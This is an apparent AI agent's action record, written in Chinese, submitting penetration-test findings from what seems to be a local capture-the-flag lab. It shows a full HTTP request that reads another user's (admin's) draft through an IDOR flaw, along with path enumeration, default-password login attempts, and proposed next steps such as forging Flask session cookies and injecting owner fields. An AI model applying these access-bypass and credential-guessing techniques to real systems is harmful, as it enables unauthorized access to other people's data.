# Action Call Record

## Action

- Name: submit_task_result
- Human Readable Thought: 

## Params

```json
{"@action":"submit_task_result","evidence_ids":["idor_other_user_draft"],"identifier":"submit_idor_attempt10","summary":"IDOR 越权成立，本 attempt 按收敛后的单一契约（idor_other_user_draft，http_exchange，含 \"admin_draft\"）重新采集并落库同名证据 idor_other_user_draft。\n\n一手 HTTP 交换全文：\n请求：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n\n响应：\nHTTP/1.1 200 OK\nServer: Werkzeug/3.0.6 Python/3.8.17\nDate: Sun, 06 Dec 2026 05:30:02 GMT\nContent-Type: text/html; charset=utf-8\nVary: Cookie\nConnection: close\nContent-Length: 1869\n\n\u003cbody 片段\u003e：\n\u003ctitle\u003eEdit Draft\u003c/title\u003e\n\u003cform method=\"POST\" action=\"/edit_draft/1\"\u003e\n\u003clabel class=\"form-control-label\" for=\"title\"\u003eTitle\u003c/label\u003e\n\u003cinput class=\"form-control form-control-lg\" id=\"title\" maxlength=\"100\" minlength=\"1\" name=\"title\" required type=\"text\" value=\"admin_draft\"\u003e\n\u003ctextarea class=\"form-control form-control-lg\" id=\"content\" name=\"content\" required\u003e\u003c/textarea\u003e\n\n判定：普通账号 raideruser01 用自身会话读取 admin 的草稿 ID=1，返回 200 且完整渲染 title=admin_draft（该对象不属于 raideruser01），服务端未做对象级属主校验 → IDOR 成立。\nartifact：.../task_plan-task63c3fdc6.../tool_calls/1_do_http_request_a10_get_edit_draft_1/combined_output.txt\n\n配套已确认事实（同会话历史实测，可复现）：\n- 自身对照 GET /edit_draft/2 → 200 / Content-Length 1970（title=\"raideruser01 baseline draft\"）\n- 不存在对照 GET /edit_draft/99 → 404 / Content-Length 207\n- 垂直越权 GET /admin/drafts（普通账号）→ 200 / Content-Length 1370，`\u003ctitle\u003eadmin's Drafts\u003c/title\u003e`、`\u003ch3\u003eadmin_draft\u003c/h3\u003e\u003ca href=\"/edit_draft/1\"\u003e`\n- 枚举 /edit_draft/1-60 仅 1、2 存在（45 包全 404）；/admin/* 子路由与顶层 /flag /secret /config /settings /internal /backup /export 全 404；keyword=flag 扫描 /edit_draft/1 未命中；admin/admin 与 admin/password 登录失败；POST /edit_draft/1 对非属主返回 200（无属主校验）但未造成数据变更。\n\n结论移交：IDOR 越权读取他人（admin）草稿已确证，flag 明文不在 admin_draft 标题/正文/列表/管理子路由，需 flag_retrieval 子任务继续深挖（创建草稿注入 owner/user 参数、写路径改写属主、Flask session 弱密钥伪造、注册字段影响 admin）。"}
```

